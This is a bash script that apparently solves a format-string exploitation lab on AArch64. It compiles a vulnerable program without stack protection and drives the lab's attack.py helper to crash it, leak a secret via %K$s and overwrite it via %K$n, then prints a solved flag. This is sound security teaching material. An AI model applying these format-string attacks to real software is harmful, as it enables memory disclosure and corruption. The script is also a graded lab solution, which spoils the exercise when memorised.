#!/bin/bash
# Scripted solution for the AArch64 format-string lab (formatstring-arm64).
# Drives the three graded attacks through the lab's own attack.py helper, with ASLR
# left ON (the attack reads the address the program prints in the same run); no host
# setting is touched.  crash, leak secret[1] via %K$s, write 0xa into secret[1] via
# %K$n.  Emits FMT_SOLVED when the write lands.
cd "$HOME" || exit 2
echo "[*] arch: $(uname -m)  user: $(id -un)  host ASLR=$(cat /proc/sys/kernel/randomize_va_space 2>/dev/null)"
gcc -fno-stack-protector -g -o vul_prog vul_prog.c 2>/dev/null
[ -x ./vul_prog ] || { echo "no vul_prog"; echo FMT_FAILED; exit 2; }
chmod +x attack.py 2>/dev/null

echo "[*] $(./attack.py probe)"

echo "[*] Task 1 crash:"
./attack.py crash | grep -iE 'segmentation|smashing|secret' | sed 's/^/      /' | head -3

echo "[*] Task 2 leak (ASLR on):"
LK=$(./attack.py leak)
echo "$LK" | grep -E 'original secrets|new secrets' | sed 's/^/      /'
LEAKLINE=$(echo "$LK" | grep -B1 'The original secrets:' | head -1)
echo "      leaked line: $(printf '%s' "$LEAKLINE" | cat -v | cut -c1-30)"

echo "[*] Task 3 write 0xa (ASLR on):"
WR=$(./attack.py write)
NEW=$(echo "$WR" | sed -n 's/.*The new secrets: *0x[0-9a-f]* -- 0x\([0-9a-f]*\).*/0x\1/p')
echo "      new secret[1] = $NEW (want 0xa)"
[ "$NEW" = "0xa" ] && { echo FMT_SOLVED; exit 0; }
echo FMT_FAILED; exit 1
